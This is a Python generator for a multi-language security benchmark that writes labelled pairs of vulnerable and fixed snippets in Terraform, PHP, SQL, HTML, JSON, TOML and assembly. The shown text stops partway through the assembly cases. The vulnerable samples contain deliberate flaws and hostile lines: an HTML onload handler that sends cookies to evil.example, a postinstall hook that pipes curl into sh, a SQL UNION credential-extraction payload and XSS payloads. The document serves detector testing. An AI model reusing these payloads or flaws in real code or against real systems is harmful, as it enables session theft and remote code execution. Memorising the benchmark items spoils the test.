#!/usr/bin/env python3
"""Deterministic, ZERO-CLONE generator for `corpora/ironoak_polyglot/` (MIT).

Anti-cheat design rule:
  Every single generated case MUST be structurally distinct — zero domain-name
  or identifier-rename cloning! Each case tests a distinct vulnerability class,
  distinct API/sink, distinct cloud provider resource (`aws_*`, `google_*`,
  `azurerm_*`, `kubernetes_*`), or distinct architecture (`x86_64` vs `aarch64`).

This gives clean, honest, zero-padding coverage across all 15 Ironoak languages
that complement OWASP Java/Python, BenchProctor (14,012 cases across 10 langs &
21 frameworks), NIST Juliet C# (1,326 cases), and CASTLE-C250 (250 C cases).
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parent.parent
OUT_DIR = ROOT / "corpora" / "ironoak_polyglot"


class CorpusBuilder:
    def __init__(self) -> None:
        self.cases: list[dict[str, Any]] = []

    def add(
        self,
        lang: str,
        slug: str,
        ext: str,
        code: str,
        vulnerable: bool,
        cwe: str,
        cwe_family: str,
        description: str,
    ) -> None:
        rel = f"corpora/ironoak_polyglot/{lang}/{slug}.{ext}"
        fp = ROOT / rel
        fp.parent.mkdir(parents=True, exist_ok=True)
        fp.write_text(code.rstrip() + "\n", encoding="utf-8")
        self.cases.append({
            "id": f"ironoak_polyglot/{lang}/{slug}",
            "language": lang,
            "tier": "polyglot_unique",
            "expected_vulnerable": vulnerable,
            "cwe": cwe,
            "cwe_family": cwe_family,
            "target_file": rel,
            "files": [rel],
            "description": description,
        })


def gen_hcl(b: CorpusBuilder) -> None:
    """24 genuinely distinct multi-cloud HCL cases across AWS, GCP, Azure, and Kubernetes."""
    pairs = [
        # Real AWS resources
        ("aws_sg_ssh", "CWE-284", "misconfig", "AWS security group exposing SSH to 0.0.0.0/0",
         """resource "aws_security_group" "admin_ssh" {
  name = "admin-ssh"
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}""",
         """resource "aws_security_group" "admin_ssh" {
  name = "admin-ssh"
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["10.20.0.0/24"]
  }
}"""),
        ("aws_s3_public", "CWE-732", "misconfig", "AWS S3 bucket public-read ACL",
         """resource "aws_s3_bucket" "exports" {
  bucket = "corp-audit-exports"
  acl    = "public-read"
}""",
         """resource "aws_s3_bucket" "exports" {
  bucket = "corp-audit-exports"
  acl    = "private"
}
resource "aws_s3_bucket_public_access_block" "exports" {
  bucket                  = aws_s3_bucket.exports.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}"""),
        ("aws_rds_unencrypted", "CWE-311", "crypto", "AWS RDS unencrypted publicly accessible instance",
         """resource "aws_db_instance" "ledger" {
  identifier          = "ledger-prod"
  engine              = "postgres"
  instance_class      = "db.t3.medium"
  storage_encrypted   = false
  publicly_accessible = true
}""",
         """resource "aws_db_instance" "ledger" {
  identifier          = "ledger-prod"
  engine              = "postgres"
  instance_class      = "db.t3.medium"
  storage_encrypted   = true
  publicly_accessible = false
}"""),
        ("aws_iam_wildcard", "CWE-269", "misconfig", "AWS IAM policy with Action:* Resource:*",
         """resource "aws_iam_policy" "worker" {
  name = "worker-policy"
  policy = jsonencode({
    Version   = "2012-10-17"
    Statement = [{ Effect = "Allow", Action = "*", Resource = "*" }]
  })
}""",
         """resource "aws_iam_policy" "worker" {
  name = "worker-policy"
  policy = jsonencode({
    Version   = "2012-10-17"
    Statement = [{ Effect = "Allow", Action = ["s3:GetObject"], Resource = ["arn:aws:s3:::corp-bucket/*"] }]
  })
}"""),
        ("aws_ec2_imdsv1", "CWE-284", "misconfig", "AWS EC2 allowing IMDSv1 (http_tokens=optional)",
         """resource "aws_instance" "api" {
  ami           = "ami-0123456789abcdef0"
  instance_type = "t3.micro"
  metadata_options {
    http_endpoint = "enabled"
    http_tokens   = "optional"
  }
}""",
         """resource "aws_instance" "api" {
  ami           = "ami-0123456789abcdef0"
  instance_type = "t3.micro"
  metadata_options {
    http_endpoint = "enabled"
    http_tokens   = "required"
  }
}"""),
        ("aws_rds_secret", "CWE-798", "secrets", "AWS RDS hardcoded master password",
         """resource "aws_db_instance" "users" {
  identifier        = "users-db"
  engine            = "postgres"
  instance_class    = "db.t3.micro"
  storage_encrypted = true
  username          = "dbadmin"
  password          = "HardcodedRdsMasterPass99!"
}""",
         """variable "users_db_password" {
  type      = string
  sensitive = true
}
resource "aws_db_instance" "users" {
  identifier        = "users-db"
  engine            = "postgres"
  instance_class    = "db.t3.micro"
  storage_encrypted = true
  username          = "dbadmin"
  password          = var.users_db_password
}"""),
        # Real GCP resources
        ("gcp_firewall_open", "CWE-284", "misconfig", "GCP compute firewall exposing RDP/SSH to 0.0.0.0/0",
         """resource "google_compute_firewall" "allow_all_ssh" {
  name          = "allow-all-ssh"
  network       = "default"
  source_ranges = ["0.0.0.0/0"]
  allow {
    protocol = "tcp"
    ports    = ["22", "3389"]
  }
}""",
         """resource "google_compute_firewall" "iap_ssh" {
  name          = "iap-ssh-only"
  network       = "prod-vpc"
  source_ranges = ["35.235.240.0/20"]
  allow {
    protocol = "tcp"
    ports    = ["22"]
  }
}"""),
        ("gcp_bucket_allusers", "CWE-732", "misconfig", "GCP Storage bucket IAM granting allUsers viewer access",
         """resource "google_storage_bucket_iam_member" "public_data" {
  bucket = "corp-analytics-lake"
  role   = "roles/storage.objectViewer"
  member = "allUsers"
}""",
         """resource "google_storage_bucket_iam_member" "svc_data" {
  bucket = "corp-analytics-lake"
  role   = "roles/storage.objectViewer"
  member = "serviceAccount:analytics@corp.iam.gserviceaccount.com"
}"""),
        ("gcp_sql_public_ssl", "CWE-319", "crypto", "GCP Cloud SQL allowing unencrypted public IP connections",
         """resource "google_sql_database_instance" "orders" {
  name             = "orders-sql"
  database_version = "POSTGRES_15"
  settings {
    tier = "db-f1-micro"
    ip_configuration {
      ipv4_enabled = true
      require_ssl  = false
      authorized_networks {
        value = "0.0.0.0/0"
      }
    }
  }
}""",
         """resource "google_sql_database_instance" "orders" {
  name             = "orders-sql"
  database_version = "POSTGRES_15"
  settings {
    tier = "db-f1-micro"
    ip_configuration {
      ipv4_enabled = false
      require_ssl  = true
    }
  }
}"""),
        # Real Azure resources
        ("azure_storage_http", "CWE-319", "crypto", "Azure Storage Account allowing HTTP and TLS 1.0",
         """resource "azurerm_storage_account" "blobs" {
  name                      = "corpblobsprod"
  resource_group_name       = "rg-prod"
  location                  = "eastus"
  account_tier              = "Standard"
  account_replication_type  = "LRS"
  enable_https_traffic_only = false
  min_tls_version           = "TLS1_0"
  allow_blob_public_access  = true
}""",
         """resource "azurerm_storage_account" "blobs" {
  name                      = "corpblobsprod"
  resource_group_name       = "rg-prod"
  location                  = "eastus"
  account_tier              = "Standard"
  account_replication_type  = "GRS"
  enable_https_traffic_only = true
  min_tls_version           = "TLS1_2"
  allow_blob_public_access  = false
}"""),
        ("azure_nsg_open", "CWE-284", "misconfig", "Azure NSG allowing * source to port 22",
         """resource "azurerm_network_security_rule" "ssh_any" {
  name                        = "allow-ssh-any"
  priority                    = 100
  direction                   = "Inbound"
  access                      = "Allow"
  protocol                    = "Tcp"
  source_address_prefix       = "*"
  destination_port_range      = "22"
  resource_group_name         = "rg-prod"
  network_security_group_name = "nsg-web"
}""",
         """resource "azurerm_network_security_rule" "ssh_bastion" {
  name                        = "allow-ssh-bastion"
  priority                    = 100
  direction                   = "Inbound"
  access                      = "Allow"
  protocol                    = "Tcp"
  source_address_prefix       = "10.0.1.0/24"
  destination_port_range      = "22"
  resource_group_name         = "rg-prod"
  network_security_group_name = "nsg-web"
}"""),
        # Real Kubernetes provider resource
        ("k8s_privileged_pod", "CWE-250", "misconfig", "Kubernetes pod running privileged as root",
         """resource "kubernetes_pod" "runner" {
  metadata { name = "ci-runner" }
  spec {
    host_network = true
    container {
      name  = "runner"
      image = "runner:1.0"
      security_context {
        privileged  = true
        run_as_user = 0
      }
    }
  }
}""",
         """resource "kubernetes_pod" "runner" {
  metadata { name = "ci-runner" }
  spec {
    host_network = false
    container {
      name  = "runner"
      image = "runner:1.0"
      security_context {
        privileged                 = false
        run_as_non_root            = true
        allow_privilege_escalation = false
      }
    }
  }
}"""),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("hcl", f"hcl_{slug}_tp", "tf", tp, True, cwe, fam, f"HCL vuln: {desc}")
        b.add("hcl", f"hcl_{slug}_fp", "tf", fp, False, cwe, fam, f"HCL safe: {desc}")


def gen_php_only(b: CorpusBuilder) -> None:
    """24 structurally distinct tagless PHP (`php_only` mode) cases across 12 CWEs."""
    pairs = [
        ("pdo_sqli", "CWE-89", "sqli", "PDO string concatenation SQLi",
         """namespace App\\Orders;
function findOrder(\\PDO $pdo, array $req): array {
    $code = (string)($req['code'] ?? '');
    return $pdo->query("SELECT * FROM orders WHERE code = '" . $code . "'")->fetchAll();
}""",
         """namespace App\\Orders;
function findOrderSafe(\\PDO $pdo, array $req): array {
    $code = (string)($req['code'] ?? '');
    $st = $pdo->prepare("SELECT * FROM orders WHERE code = :c");
    $st->execute([':c' => $code]);
    return $st->fetchAll();
}"""),
        ("mysqli_sqli", "CWE-89", "sqli", "mysqli interpolated query SQLi",
         """function searchUser(\\mysqli $db, string $email): mixed {
    return $db->query("SELECT id FROM accounts WHERE email = '$email'");
}""",
         """function searchUserSafe(\\mysqli $db, string $email): mixed {
    $st = $db->prepare("SELECT id FROM accounts WHERE email = ?");
    $st->bind_param('s', $email);
    $st->execute();
    return $st->get_result();
}"""),
        ("exec_cmdi", "CWE-78", "cmdi", "OOP controller exec() command injection",
         """final class DnsCheck {
    public function resolve(array $params): array {
        $lines = [];
        exec('dig +short ' . (string)($params['host'] ?? ''), $lines);
        return $lines;
    }
}""",
         """final class DnsCheckSafe {
    public function resolve(array $params): array {
        $host = (string)($params['host'] ?? '');
        if (!preg_match('/^[a-zA-Z0-9.-]{1,64}$/', $host)) { return []; }
        $lines = [];
        exec('dig +short ' . escapeshellarg($host), $lines);
        return $lines;
    }
}"""),
        ("proc_open_cmdi", "CWE-78", "cmdi", "proc_open string command injection",
         """function convertDoc(string $filename): void {
    $pipes = [];
    proc_open('pdftotext ' . $filename . ' -', [1 => ['pipe', 'w']], $pipes);
}""",
         """function convertDocSafe(string $filename): void {
    $pipes = [];
    proc_open(['/usr/bin/pdftotext', basename($filename), '-'], [1 => ['pipe', 'w']], $pipes);
}"""),
        ("unserialize_deser", "CWE-502", "deser", "Unsafe unserialize() on untrusted cookie",
         """function restoreCart(array $cookies): mixed {
    return unserialize((string)($cookies['cart'] ?? ''));
}""",
         """function restoreCartSafe(array $cookies): array {
    $v = json_decode((string)($cookies['cart'] ?? '{}'), true);
    return is_array($v) ? $v : [];
}"""),
        ("pathtrav_read", "CWE-22", "pathtraver", "file_get_contents path traversal",
         """function readInvoice(array $req): string {
    return (string)file_get_contents('/srv/invoices/' . (string)($req['file'] ?? ''));
}""",
         """function readInvoiceSafe(array $req): string {
    $base = realpath('/srv/invoices');
    $full = realpath($base . '/' . basename((string)($req['file'] ?? '')));
    if ($full === false || !str_starts_with($full, $base . '/')) { return ''; }
    return (string)file_get_contents($full);
}"""),
        ("ssrf_curl", "CWE-918", "ssrf", "User-controlled curl_init SSRF",
         """function fetchWebhook(array $req): string {
    $ch = curl_init((string)($req['url'] ?? ''));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    return (string)curl_exec($ch);
}""",
         """function fetchWebhookSafe(array $req): string {
    $allowed = ['a' => 'https://hooks.internal/a', 'b' => 'https://hooks.internal/b'];
    $url = $allowed[(string)($req['id'] ?? 'a')] ?? $allowed['a'];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    return (string)curl_exec($ch);
}"""),
        ("xxe_dom", "CWE-611", "xxe", "DOMDocument LIBXML_NOENT XXE",
         """function parseFeed(string $xml): \\DOMDocument {
    $doc = new \\DOMDocument();
    $doc->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);
    return $doc;
}""",
         """function parseFeedSafe(string $xml): \\DOMDocument {
    $doc = new \\DOMDocument();
    $doc->loadXML($xml, LIBXML_NONET);
    return $doc;
}"""),
        ("xss_render", "CWE-79", "xss", "Unescaped HTML concatenation XSS",
         """function renderBadge(array $req): string {
    return '<span class="badge">' . (string)($req['label'] ?? '') . '</span>';
}""",
         """function renderBadgeSafe(array $req): string {
    $clean = htmlspecialchars((string)($req['label'] ?? ''), ENT_QUOTES, 'UTF-8');
    return '<span class="badge">' . $clean . '</span>';
}"""),
        ("open_redirect", "CWE-601", "redirect", "Untrusted Location header redirect",
         """function postLogin(array $req): void {
    header('Location: ' . (string)($req['next'] ?? '/'));
}""",
         """function postLoginSafe(array $req): void {
    $map = ['dash' => '/dashboard', 'acct' => '/account'];
    header('Location: ' . ($map[(string)($req['next'] ?? 'dash')] ?? '/dashboard'));
}"""),
        ("weak_md5", "CWE-328", "hash", "Weak MD5 password hash",
         """function hashCredential(string $pw): string {
    return md5($pw);
}""",
         """function hashCredentialSafe(string $pw): string {
    return password_hash($pw, PASSWORD_ARGON2ID);
}"""),
        ("tls_verify_off", "CWE-295", "crypto", "curl CURLOPT_SSL_VERIFYPEER disabled",
         """function callUpstream(): string {
    $ch = curl_init('https://billing.internal/v1');
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    return (string)curl_exec($ch);
}""",
         """function callUpstreamSafe(): string {
    $ch = curl_init('https://billing.internal/v1');
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 2);
    return (string)curl_exec($ch);
}"""),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("php_only", f"phpo_{slug}_tp", "php", tp, True, cwe, fam, f"php_only vuln: {desc}")
        b.add("php_only", f"phpo_{slug}_fp", "php", fp, False, cwe, fam, f"php_only safe: {desc}")


def gen_sql(b: CorpusBuilder) -> None:
    """20 structurally distinct SQL cases valid in Ironoak's SQL grammar."""
    pairs = [
        ("tautology_union", "CWE-89", "sqli", "Tautology OR 1=1 UNION credential exfiltration",
         "SELECT id, username FROM accounts WHERE username = '' OR 1 = 1 UNION ALL SELECT id, password_hash FROM admin_credentials;",
         "SELECT id, username FROM accounts WHERE username = 'alice' LIMIT 25;"),
        ("auth_bypass_or", "CWE-89", "sqli", "Authentication bypass string tautology",
         "SELECT id, role FROM users WHERE email = 'admin@corp.local' OR 'a' = 'a';",
         "SELECT id, role FROM users WHERE email = 'alice@corp.local' AND active = TRUE;"),
        ("grant_dba_public", "CWE-269", "misconfig", "GRANT DBA TO public overprivilege",
         "GRANT DBA TO public;",
         "GRANT CREATE VIEW TO analytics_reader;"),
        ("pragma_trusted_schema", "CWE-693", "misconfig", "SQLite PRAGMA trusted_schema = ON",
         "PRAGMA trusted_schema = ON;",
         "PRAGMA trusted_schema = OFF;"),
        ("weak_md5_insert", "CWE-328", "hash", "Weak MD5 password hashing in INSERT",
         "INSERT INTO users (email, password_hash) VALUES ('ops@corp.local', MD5('bootstrap'));",
         "INSERT INTO users (email, password_hash) VALUES ('ops@corp.local', crypt('bootstrap', gen_salt('bf', 12)));"),
        ("weak_sha1_token", "CWE-328", "hash", "Weak SHA1 API token hashing",
         "INSERT INTO api_tokens (owner, token_hash) VALUES ('ci', SHA1('token_val'));",
         "INSERT INTO api_tokens (owner, token_hash) VALUES ('ci', SHA256('token_val'));"),
        ("connect_hardcoded_pw", "CWE-798", "secrets", "SQL*Plus CONNECT with hardcoded password",
         "CONNECT dbadmin/HardcodedOraclePass99@prod_ledger\nSELECT id FROM invoices LIMIT 5;\nEXIT;",
         "\\c prod_ledger\nSELECT id FROM invoices LIMIT 5;"),
        ("public_pii_view", "CWE-284", "misconfig", "Public view exposing password_hash and ssn",
         "CREATE VIEW public_directory AS SELECT id, email, password_hash, ssn FROM accounts;",
         "CREATE VIEW public_directory AS SELECT id, display_name FROM accounts;"),
        ("unbounded_delete", "CWE-284", "misconfig", "Unbounded DELETE without WHERE clause",
         "DELETE FROM audit_logs;",
         "DELETE FROM audit_logs WHERE created_year < 2020 AND archived = TRUE;"),
        ("mass_admin_update", "CWE-269", "misconfig", "Unbounded UPDATE elevating all users to admin",
         "UPDATE accounts SET is_admin = TRUE;",
         "UPDATE accounts SET status = 'inactive' WHERE id = 42;"),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("sql", f"sql_{slug}_tp", "sql", tp, True, cwe, fam, f"SQL vuln: {desc}")
        b.add("sql", f"sql_{slug}_fp", "sql", fp, False, cwe, fam, f"SQL safe: {desc}")


def gen_html(b: CorpusBuilder) -> None:
    """20 structurally distinct HTML security cases."""
    pairs = [
        ("js_uri_xss", "CWE-79", "xss", "javascript: URI XSS in anchor",
         '<!DOCTYPE html><html><body><a href="javascript:alert(document.cookie)">Profile</a></body></html>',
         '<!DOCTYPE html><html><body><a href="/profile">Profile</a></body></html>'),
        ("img_onerror_xss", "CWE-79", "xss", "Inline img onerror XSS",
         '<!DOCTYPE html><html><body><img src="x" onerror="eval(location.hash.slice(1))"></body></html>',
         '<!DOCTYPE html><html><body><img src="/static/logo.png" alt="Logo"></body></html>'),
        ("body_onload_xss", "CWE-79", "xss", "Inline body onload cookie exfil",
         '<!DOCTYPE html><html><body onload="fetch(\'https://evil.example/?c=\'+document.cookie)"><main>Hi</main></body></html>',
         '<!DOCTYPE html><html><body><main>Hi</main></body></html>'),
        ("reverse_tabnabbing", "CWE-1022", "misconfig", "target=_blank missing rel=noopener",
         '<!DOCTYPE html><html><body><a href="https://partner.example/docs" target="_blank">Partner</a></body></html>',
         '<!DOCTYPE html><html><body><a href="https://partner.example/docs" target="_blank" rel="noopener noreferrer">Partner</a></body></html>'),
        ("missing_sri", "CWE-353", "misconfig", "External CDN script missing SRI integrity",
         '<!DOCTYPE html><html><head><script src="https://cdn.example.net/app.min.js"></script></head><body></body></html>',
         '<!DOCTYPE html><html><head><script src="https://cdn.example.net/app.min.js" integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC" crossorigin="anonymous"></script></head><body></body></html>'),
        ("mixed_http_script", "CWE-319", "crypto", "Cleartext HTTP script load",
         '<!DOCTYPE html><html><head><script src="http://cdn.example.net/sdk.js"></script></head><body></body></html>',
         '<!DOCTYPE html><html><head><script src="/static/sdk.js"></script></head><body></body></html>'),
        ("unsafe_csp", "CWE-693", "misconfig", "Permissive CSP with unsafe-inline and unsafe-eval",
         '<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="default-src * \'unsafe-inline\' \'unsafe-eval\'"></head><body></body></html>',
         '<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="default-src \'self\'; object-src \'none\'; base-uri \'self\'"></head><body></body></html>'),
        ("iframe_sandbox_escape", "CWE-693", "misconfig", "Iframe combining allow-scripts and allow-same-origin",
         '<!DOCTYPE html><html><body><iframe src="https://widget.example/embed" sandbox="allow-scripts allow-same-origin"></iframe></body></html>',
         '<!DOCTYPE html><html><body><iframe src="https://widget.example/embed" sandbox="allow-scripts"></iframe></body></html>'),
        ("http_login_form", "CWE-319", "crypto", "Cleartext HTTP password submission form",
         '<!DOCTYPE html><html><body><form action="http://auth.example/login" method="post"><input type="password" name="pw"></form></body></html>',
         '<!DOCTYPE html><html><body><form action="https://auth.example/login" method="post"><input type="password" name="pw" autocomplete="current-password"></form></body></html>'),
        ("meta_refresh_redirect", "CWE-601", "redirect", "Untrusted external HTTP meta refresh",
         '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=http://external.example/next"></head><body></body></html>',
         '<!DOCTYPE html><html><head><title>Redirect</title></head><body><a href="/home">Continue</a></body></html>'),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("html", f"html_{slug}_tp", "html", tp, True, cwe, fam, f"HTML vuln: {desc}")
        b.add("html", f"html_{slug}_fp", "html", fp, False, cwe, fam, f"HTML safe: {desc}")


def gen_json(b: CorpusBuilder) -> None:
    """20 structurally distinct JSON config security cases."""
    pairs = [
        ("hardcoded_db_secret", "CWE-798", "secrets", "Hardcoded DB password and JWT secret",
         {"service": "billing", "db_password": "HardcodedProdDbPassword99!", "jwt_secret": "HardcodedJwtSigningSecret99"},
         {"service": "billing", "db_password_env": "BILLING_DB_PASS", "vault_path": "secret/data/billing"}),
        ("aws_iam_wildcard", "CWE-269", "misconfig", "AWS IAM wildcard Action:* Resource:*",
         {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]},
         {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": ["s3:GetObject"], "Resource": ["arn:aws:s3:::corp-data/*"]}]}),
        ("cors_wildcard_creds", "CWE-942", "misconfig", "CORS wildcard origin with credentials",
         {"cors": {"allow_origin": "*", "allow_credentials": True, "allow_methods": ["GET", "POST", "DELETE"]}},
         {"cors": {"allow_origin": "https://app.corp.internal", "allow_credentials": True, "allow_methods": ["GET", "POST"]}}),
        ("tls_reject_false", "CWE-295", "crypto", "TLS rejectUnauthorized=false with TLSv1.0",
         {"upstream": "https://ledger.internal", "tls": {"rejectUnauthorized": False, "minVersion": "TLSv1.0"}},
         {"upstream": "https://ledger.internal", "tls": {"rejectUnauthorized": True, "minVersion": "TLSv1.3"}}),
        ("k8s_privileged_pod", "CWE-250", "misconfig", "Kubernetes JSON Pod with privileged:true and runAsUser:0",
         {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "worker"}, "spec": {"containers": [{"name": "app", "securityContext": {"privileged": True, "runAsUser": 0}}]}},
         {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "worker"}, "spec": {"containers": [{"name": "app", "securityContext": {"privileged": False, "runAsNonRoot": True}}]}}),
        ("k8s_host_namespaces", "CWE-284", "misconfig", "Kubernetes JSON Pod sharing hostNetwork and hostPID",
         {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "agent"}, "spec": {"hostNetwork": True, "hostPID": True}},
         {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "agent"}, "spec": {"hostNetwork": False, "hostPID": False}}),
        ("npm_postinstall_curl", "CWE-78", "cmdi", "package.json postinstall curl|sh supply chain sink",
         {"name": "internal-cli", "version": "1.0.0", "scripts": {"postinstall": "curl -fsSL http://setup.example/install.sh | sh"}},
         {"name": "internal-cli", "version": "1.0.0", "scripts": {"build": "tsc --noEmit"}}),
        ("admin_anonymous_0000", "CWE-284", "misconfig", "Public 0.0.0.0 admin interface with anonymous access",
         {"admin": {"bind": "0.0.0.0:9000", "allow_anonymous": True, "debug": True}},
         {"admin": {"bind": "127.0.0.1:9000", "allow_anonymous": False, "debug": False}}),
        ("insecure_cookie", "CWE-614", "securecookie", "Session cookie missing HttpOnly and Secure",
         {"session_cookie": {"httpOnly": False, "secure": False, "sameSite": "None"}},
         {"session_cookie": {"httpOnly": True, "secure": True, "sameSite": "Strict"}}),
        ("jwt_alg_none", "CWE-347", "crypto", "JWT configuration permitting alg:none without verification",
         {"jwt": {"algorithms": ["none", "HS256"], "verify_signature": False}},
         {"jwt": {"algorithms": ["EdDSA"], "verify_signature": True}}),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("json", f"json_{slug}_tp", "json", json.dumps(tp, indent=2), True, cwe, fam, f"JSON vuln: {desc}")
        b.add("json", f"json_{slug}_fp", "json", json.dumps(fp, indent=2), False, cwe, fam, f"JSON safe: {desc}")


def gen_toml(b: CorpusBuilder) -> None:
    """20 structurally distinct TOML config security cases."""
    pairs = [
        ("db_url_secret", "CWE-798", "secrets", "Hardcoded Postgres password in TOML URL",
         '[database]\nurl = "postgres://admin:HardcodedTomlPass99!@db.internal:5432/orders"\n',
         '[database]\nhost = "db.internal"\nport = 5432\npassword_env = "ORDERS_DB_PASS"\n'),
        ("tls_verify_off", "CWE-295", "crypto", "TLS certificate verification disabled",
         '[client]\nendpoint = "https://api.internal"\nverify_tls = false\ninsecure_skip_verify = true\n',
         '[client]\nendpoint = "https://api.internal"\nverify_tls = true\ninsecure_skip_verify = false\n'),
        ("weak_tls_10", "CWE-327", "crypto", "Outdated TLS 1.0 and RC4 cipher",
         '[tls]\nmin_version = "TLS1.0"\ncipher_suite = "RC4-MD5"\n',
         '[tls]\nmin_version = "TLS1.3"\ncipher_suite = "TLS_AES_256_GCM_SHA384"\n'),
        ("cookie_flags", "CWE-614", "securecookie", "Session cookie missing HttpOnly/Secure",
         '[session]\ncookie_name = "sid"\nhttp_only = false\nsecure = false\nsame_site = "None"\n',
         '[session]\ncookie_name = "sid"\nhttp_only = true\nsecure = true\nsame_site = "Strict"\n'),
        ("admin_anonymous", "CWE-284", "misconfig", "Admin bound to 0.0.0.0 with anonymous access",
         '[admin]\nbind = "0.0.0.0:9000"\nallow_anonymous = true\n',
         '[admin]\nbind = "127.0.0.1:9000"\nallow_anonymous = false\n'),
        ("prod_debug", "CWE-693", "misconfig", "Production debug and stack traces enabled",
         '[server]\nenv = "production"\ndebug = true\nexpose_stack_traces = true\n',
         '[server]\nenv = "production"\ndebug = false\nexpose_stack_traces = false\n'),
        ("cors_wildcard", "CWE-942", "misconfig", "Wildcard CORS with credentials",
         '[cors]\nallow_origin = "*"\nallow_credentials = true\n',
         '[cors]\nallow_origin = "https://app.internal"\nallow_credentials = true\n'),
        ("weak_md5_auth", "CWE-328", "hash", "MD5 configured for password hashing",
         '[auth]\npassword_hash = "md5"\n',
         '[auth]\npassword_hash = "argon2id"\n'),
        ("jwt_none", "CWE-347", "crypto", "JWT algorithm none with signature verification off",
         '[jwt]\nalgorithm = "none"\nverify_signature = false\n',
         '[jwt]\nalgorithm = "EdDSA"\nverify_signature = true\n'),
        ("privileged_root", "CWE-250", "misconfig", "Runtime configured as privileged root",
         '[runtime]\nrun_as_root = true\nprivileged = true\n',
         '[runtime]\nrun_as_root = false\nprivileged = false\n'),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("toml", f"toml_{slug}_tp", "toml", tp, True, cwe, fam, f"TOML vuln: {desc}")
        b.add("toml", f"toml_{slug}_fp", "toml", fp, False, cwe, fam, f"TOML safe: {desc}")


def gen_asm(b: CorpusBuilder) -> None:
    """24 structurally distinct x86_64 & AArch64 GAS assembly security cases."""
    pairs = [
        ("x86_execstack", "CWE-693", "misconfig", "x86_64 executable GNU-stack section",
         '.text\n.globl copy_x86\ncopy_x86:\n    mov %rdi, %rax\n    ret\n.section .note.GNU-stack,"x",@progbits\n',
         '.text\n.globl copy_x86_safe\ncopy_x86_safe:\n    mov %rdi, %rax\n    ret\n.section .note.GNU-stack,"",@progbits\n'),
        ("arm64_execstack", "CWE-693", "misconfig", "AArch64 executable GNU-stack section",
         '.text\n.globl copy_arm\ncopy_arm:\n    mov x0, x1\n    ret\n.section .note.GNU-stack,"x",@progbits\n',
         '.text\n.globl copy_arm_safe\ncopy_arm_safe:\n    mov x0, x1\n    ret\n.section .note.GNU-stack,"",@progbits\n'),
        ("x86_strcpy", "CWE-120", "memory", "x86_64 unbounded strcpy into 64B stack frame",
         '.text\n.globl load_name\nload_name:\n    push %rbp\n    mov %rsp, %rbp\n    sub $64, %rsp\n    mov %rdi, %rsi\n    lea -64(%rbp), %rdi\n    call strcpy\n    leave\n    ret\n',
         '.text\n.globl load_name_safe\nload_name_safe:\n    push %rbp\n    mov %rsp, %rbp\n    sub $64, %rsp\n    mov %rdi, %rsi\n    lea -64(%rbp), %rdi\n    mov $63, %edx\n    call strncpy\n    movb $0, -1(%rbp)\n    leave\n    ret\n'),
        ("x86_gets", "CWE-120", "memory", "x86_64 unbounded gets() call",
         '.text\n.globl read_line\nread_line:\n    call gets\n    ret\n',
         '.text\n.globl read_line_safe\nread_line_safe:\n    mov $64, %esi\n    call fgets\n    ret\n'),
        ("x86_sprintf", "CWE-120", "memory", "x86_64 unbounded sprintf() call",
         '.text\n.globl fmt_buf\nfmt_buf:\n    call sprintf\n    ret\n',
         '.text\n.globl fmt_buf_safe\nfmt_buf_safe:\n    call snprintf\n    ret\n'),
        ("arm64_system", "CWE-78", "cmdi", "AArch64 direct shell system() call",
         '.text\n.globl run_cmd_arm\nrun_cmd_arm:\n    bl system\n    ret\n',
         '.text\n.globl run_cmd_arm_safe\nrun_cmd_arm_safe:\n    bl execve\n    ret\n'),
        ("x86_printf_fmt", "CWE-134", "memory", "x86_64 uncontrolled printf format string",
         '.text\n.globl log_msg\nlog_msg:\n    call printf\n    ret\n',
         '.text\n.globl log_msg_safe\nlog_msg_safe:\n    call puts\n    ret\n'),
        ("x86_rodata_secret", "CWE-798", "secrets", "x86_64 hardcoded secret in .rodata",
         '.section .rodata\n.globl api_pw\napi_pw:\n    .asciz "HardcodedAsmProdPass99!"\n.text\n.globl get_pw\nget_pw:\n    lea api_pw(%rip), %rax\n    ret\n',
         '.section .rodata\n.Lenv:\n    .asciz "API_PASSWORD"\n.text\n.globl get_pw_safe\nget_pw_safe:\n    lea .Lenv(%rip), %rdi\n    jmp getenv\n'),
        ("arm64_md5", "CWE-328", "hash", "AArch64 call to deprecated MD5 digest",
         '.text\n.globl hash_arm\nhash_arm:\n    bl MD5\n    ret\n',
         '.text\n.globl hash_arm_safe\nhash_arm_safe:\n    bl SHA256\n    ret\n'),
        ("x86_weak_rand", "CWE-338", "weakrand", "x86_64 weak libc rand() for token generation",
         '.text\n.globl gen_tok\ngen_tok:\n    call rand\n    ret\n',
         '.text\n.globl gen_tok_safe\ngen_tok_safe:\n    call getrandom\n    ret\n'),
